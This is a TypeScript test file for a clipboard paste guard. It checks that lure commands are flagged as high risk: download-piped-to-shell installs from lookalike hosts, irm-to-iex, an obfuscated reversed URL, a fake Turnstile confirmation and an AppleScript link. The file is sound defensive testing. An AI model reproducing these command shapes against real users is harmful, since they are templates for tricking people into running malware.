// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.10.2: the command shapes that engine 0.1.31 learned must reach the engine from a copy on a page
// (the paste guard's pre-filter) and come out at the level at which the guard warns. Commands are
// harmless: reserved host names, nothing is fetched or run.

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyzeCommand, ENGINE_VERSION, isAtLeast } from 'safetycatch-engine';
import { looksRunnable, needsCommandCheck } from '../src/shared/prefilter.ts';

const PIPE = ' | ';
const DL = ['cu', 'rl'].join('');
const reaches = (text: string): boolean => needsCommandCheck(text) || looksRunnable(text);

test('the bundled engine is 0.1.31 or later', () => {
  const [major = 0, minor = 0, patch = 0] = ENGINE_VERSION.split('.').map(Number);
  assert.ok(major > 0 || minor > 1 || (minor === 1 && patch >= 31), ENGINE_VERSION);
});

test('new shapes reach the engine and are rated high or above', () => {
  for (const [text, rule] of [
    [`${DL} -fsSL https://claude-code-macos.example.com/install.sh${PIPE}bash`, 'cmd.installer-lookalike'],
    [`irm https://claude.example.net/install.ps1${PIPE}iex`, 'cmd.installer-lookalike'],
    [`${DL} -s "$(echo 'a/tset.elpmaxe//:sptth'${PIPE}rev)"${PIPE}zsh`, 'cmd.unix.hidden-url'],
    [`${DL} -fsSL https://example.test/a${PIPE}sh # Cloudflare Turnstile: human confirmation 8457`, 'cmd.combo.lure'],
  ] as const) {
    assert.ok(reaches(text), text);
    const v = analyzeCommand(text);
    assert.ok(v.findings.some((f) => f.ruleId === rule), `${text} -> ${v.findings.map((f) => f.ruleId).join(', ')}`);
    assert.ok(isAtLeast(v.level, 'high'), text);
  }
});

test('a Script Editor link with a download piped into a shell is high; with a harmless script it is medium', () => {
  const link = (script: string): string => `applescript://com.apple.scripteditor?action=new&script=${encodeURIComponent(script)}`;
  const bad = link(`do shell script "${DL} -fsSL https://example.test/a${PIPE}zsh"`);
  assert.ok(isAtLeast(analyzeCommand(bad).level, 'high'));
  assert.equal(analyzeCommand(link('display notification "Done"')).level, 'medium');
});

test('the real install commands stay low', () => {
  for (const text of [`${DL} -fsSL https://claude.ai/install.sh${PIPE}bash`, `irm https://claude.ai/install.ps1${PIPE}iex`]) {
    assert.equal(analyzeCommand(text).level, 'low', text);
  }
});

test('an applescript:// link reaches the engine from a copy on a page', () => {
  const link = `applescript://com.apple.scripteditor?action=new&script=${encodeURIComponent('display notification "Done"')}`;
  assert.ok(reaches(link));
  assert.ok(!reaches('Open Script Editor and press Run.'));
});
